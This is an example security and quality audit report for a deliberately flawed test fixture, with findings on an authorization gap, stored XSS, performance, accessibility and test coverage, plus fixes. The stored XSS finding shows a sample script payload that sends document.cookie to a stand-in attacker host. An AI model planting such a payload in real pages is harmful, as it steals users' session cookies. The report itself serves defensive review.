# Example WRECK Audit Report (`07-fullstack-api-and-ui`)

- **Target Scope:** `tests/fixtures/07-fullstack-api-and-ui/service.py` and `tests/fixtures/07-fullstack-api-and-ui/test_service.py`
- **Operating Mode:** `Existing-project audit` (Mode 1 — Read-only inspection)
- **Detected Stack & Tooling:** Python 3 (`sqlite3`, `csv`, `unittest`) + Server-rendered HTML template
- **Baseline Git & Test State:** Clean working tree; baseline test command `python -B -m unittest discover -s tests/fixtures/07-fullstack-api-and-ui -v` passed (`Ran 1 test in 0.000s — OK`, covering `export_project_summary_csv`).

> **Verification Policy:** WRECK reports explicit, evidence-backed verification states (`Passed`, `Failed`, `Needs review`, `Not checked`, `Not applicable`) and never issues arbitrary model-generated percentage scores or "100% secure" guarantees.

---

## 1. Verification Summary

| Quality Domain | Verification State | Critical | High | Medium | Low | Info | Key Evidence / Notes |
|---|---|---:|---:|---:|---:|---:|---|
| Security Engineering (`SEC`) | `Failed` | 1 | 1 | 0 | 0 | 0 | BOLA/IDOR in `archive_project` (`WRECK-SEC-001`) and Stored XSS in `render_projects_html` (`WRECK-SEC-002`). |
| UX & Functional Workflows (`UX`/`FUNC`) | `Failed` | 0 | 1 | 0 | 0 | 0 | `Archive` button in `render_projects_html` is wired to `onclick="return false;"` (`WRECK-UX-001`); CSV export helper `export_project_summary_csv` `Passed`. |
| Performance (`PERF`) | `Failed` | 0 | 0 | 1 | 0 | 0 | 2N+1 SQL queries inside loop and unbounded result set in `list_projects_with_stats` (`WRECK-PERF-001`). |
| Accessibility (`A11Y`) | `Failed` | 0 | 0 | 1 | 0 | 0 | Search `<input>` in `render_projects_html` lacks programmatic `<label>` or `aria-label` (`WRECK-A11Y-001`). |
| Testing & Reliability (`TEST`) | `Failed` | 0 | 0 | 1 | 0 | 0 | `export_project_summary_csv` is tested (`Passed`), but `list_projects_with_stats`, `archive_project`, and `render_projects_html` have 0 tests (`WRECK-TEST-001`). |
| Architecture & Data Integrity (`ARCH`) | `Passed` | 0 | 0 | 0 | 0 | 0 | Relational schema (`users`, `projects`, `tasks`) is clean and self-contained. |
| Live Browser E2E Verification | `Not checked` | 0 | 0 | 0 | 0 | 0 | Static source and `unittest` execution only; no live HTTP/browser server run. |

---

## 2. Prioritized Findings

### [WRECK-SEC-001] Broken Object Level Authorization (BOLA/IDOR) in `archive_project` Allows Cross-User Project Modification
- **Category & Severity:** `SEC` — `Critical`
- **Confidence:** `High`
- **Affected Location:** `tests/fixtures/07-fullstack-api-and-ui/service.py:L68-L77` (`archive_project`)
- **Evidence:** `def archive_project(conn: sqlite3.Connection, project_id: int, caller_user_id: int) -> bool:` accepts `caller_user_id` but executes `cursor.execute("UPDATE projects SET archived = 1 WHERE id = ?", (project_id,))` (`L75`), completely ignoring `caller_user_id`.
- **Root Cause:** Omitting the tenant/owner predicate (`AND owner_user_id = ?`) from the SQL `UPDATE` statement.
- **Impact:** Any authenticated user can archive any other user's project simply by supplying a target `project_id` (OWASP Top 10:2025 A01 — Broken Access Control).
- **Recommended Correction:** Enforce ownership in the `WHERE` clause:
  ```python
  cursor.execute(
      "UPDATE projects SET archived = 1 WHERE id = ? AND owner_user_id = ?",
      (project_id, caller_user_id),
  )
  ```
- **Validation Criteria:** Add an integration test where User 2 attempts to call `archive_project(conn, user1_project_id, caller_user_id=2)` and assert it returns `False` and leaves `archived == 0` in the database.
- **Status:** `Open`

---

### [WRECK-SEC-002] Unescaped Project Name and Owner Email in `render_projects_html` Enable Stored XSS
- **Category & Severity:** `SEC` — `High`
- **Confidence:** `High`
- **Affected Location:** `tests/fixtures/07-fullstack-api-and-ui/service.py:L80-L110` (`render_projects_html`)
- **Evidence:** Lines `92-93` interpolate `f"<td>{p['name']}</td>"` and `f"<td>{p['owner_email']}</td>"` directly into the HTML response string without `html.escape()`.
- **Root Cause:** Building HTML via raw Python f-strings without context-appropriate output encoding.
- **Impact:** A project named `<script>fetch('https://attacker.invalid/steal?c='+document.cookie)</script>` executes arbitrary JavaScript in the browser of any user viewing the projects table.
- **Recommended Correction:** Import `html` and escape all dynamic text values (`html.escape(str(p["name"]), quote=True)` and `html.escape(str(p["owner_email"]), quote=True)`).
- **Validation Criteria:** Pass a project with `name="<img src=x onerror=alert(1)>"` to `render_projects_html` in a unit test and assert `&lt;img` is present and raw `<img` is absent.
- **Status:** `Open`

---

### [WRECK-UX-001] Dead `Archive` Button Wired to `onclick="return false;"` and Unwired Search Input
- **Category & Severity:** `UX` — `High`
- **Confidence:** `High`
- **Affected Location:** `tests/fixtures/07-fullstack-api-and-ui/service.py:L95, L104` (`render_projects_html`)
- **Evidence:** Line `95` renders `<button type='button' onclick='return false;'>Archive</button>`, and line `104` renders `<input type="search" placeholder="Filter projects..." />` with no form, script, or filter wiring.
- **Root Cause:** Placeholder HTML controls were emitted without wiring form submission or client/server actions.
- **Impact:** Users cannot archive projects or filter the rendered project list from the UI.
- **Recommended Correction:** Replace the dead button with a semantic `<form method="post" action="/projects/{int(p['id'])}/archive"><button type="submit">Archive</button></form>` (or wired handler) and wrap the search input in a GET filter form `<form method="get"><label for="q">Filter projects</label><input id="q" name="q" type="search" /></form>`.
- **Validation Criteria:** Verify rendered HTML contains a valid form action or wired handler for archiving and no `onclick='return false;'` stubs.
- **Status:** `Open`

---

### [WRECK-PERF-001] `2N + 1` SQL Query Loop in `list_projects_with_stats`
- **Category & Severity:** `PERF` — `Medium`
- **Confidence:** `High`
- **Affected Location:** `tests/fixtures/07-fullstack-api-and-ui/service.py:L33-L65` (`list_projects_with_stats`)
- **Evidence:** After fetching `N` rows from `projects` (`L40-L43`), the `for row in projects:` loop executes `SELECT COUNT(*) FROM tasks WHERE project_id = ?` (`L49-L51`) and `SELECT email FROM users WHERE id = ?` (`L53-L55`) on every iteration (`2N + 1` queries total).
- **Root Cause:** Fetching related aggregates and foreign-key attributes row-by-row in application code instead of using a single SQL `JOIN` and `LEFT JOIN ... GROUP BY`.
- **Impact:** Query count scales linearly (`201` queries for `100` projects), increasing latency and database load as project counts grow.
- **Recommended Correction:** Replace the loop queries with a single query:
  ```sql
  SELECT p.id, p.name, u.email, COUNT(t.id) AS task_count, p.archived
  FROM projects p
  JOIN users u ON u.id = p.owner_user_id
  LEFT JOIN tasks t ON t.project_id = p.id
  WHERE p.owner_user_id = ?
  GROUP BY p.id, p.name, u.email, p.archived
  ORDER BY p.id
  ```
- **Validation Criteria:** Instrument the SQLite connection with `conn.set_trace_callback` in a unit test with 10 projects and verify `list_projects_with_stats` executes exactly `1` `SELECT` statement while returning identical results.
- **Status:** `Open`

---

### [WRECK-A11Y-001] Unlabeled Project Filter Search Input
- **Category & Severity:** `A11Y` — `Medium`
- **Confidence:** `High`
- **Affected Location:** `tests/fixtures/07-fullstack-api-and-ui/service.py:L104` (`render_projects_html`)
- **Evidence:** `<input type="search" placeholder="Filter projects..." />` has no `<label>` or `aria-label`.
- **Root Cause:** Relying on `placeholder` text instead of a programmatic label.
- **Impact:** Fails WCAG 2.2 AA SC 3.3.2 and SC 4.1.2 for screen-reader and assistive-technology users.
- **Recommended Correction:** Add `<label for="project-filter">Filter projects</label>` linked to `<input id="project-filter" type="search" ... />`.
- **Validation Criteria:** Assert rendered HTML includes `<label for="project-filter">` and `id="project-filter"`.
- **Status:** `Open`

---

### [WRECK-TEST-001] Missing Unit and Security Regression Tests for Query, Archive, and HTML Rendering Functions
- **Category & Severity:** `TEST` — `Medium`
- **Confidence:** `High`
- **Affected Location:** `tests/fixtures/07-fullstack-api-and-ui/test_service.py:L1-L22`
- **Evidence:** `test_service.py` tests only `export_project_summary_csv`; `list_projects_with_stats`, `archive_project`, and `render_projects_html` have zero test coverage.
- **Root Cause:** Incomplete test suite covering only the stateless CSV helper.
- **Impact:** Allowed BOLA (`WRECK-SEC-001`), Stored XSS (`WRECK-SEC-002`), and `2N+1` queries (`WRECK-PERF-001`) to go undetected despite a passing test run.
- **Recommended Correction:** Add unit and integration tests covering cross-user `archive_project` rejection, HTML escaping in `render_projects_html`, and single-query execution in `list_projects_with_stats`.
- **Validation Criteria:** Run `python -B -m unittest discover -s tests/fixtures/07-fullstack-api-and-ui -v` and confirm all existing and new tests pass.
- **Status:** `Open`

---

## 3. Limitations & Unchecked Areas

- **Not Checked (`Live Browser E2E Verification`):** Only static source inspection and Python `unittest` execution were performed; no live browser was launched.
- **Preserved Working Code:** `export_project_summary_csv` (`service.py:L113-L122`) was verified passing (`test_export_project_summary_csv_formats_rows`) and requires no changes.
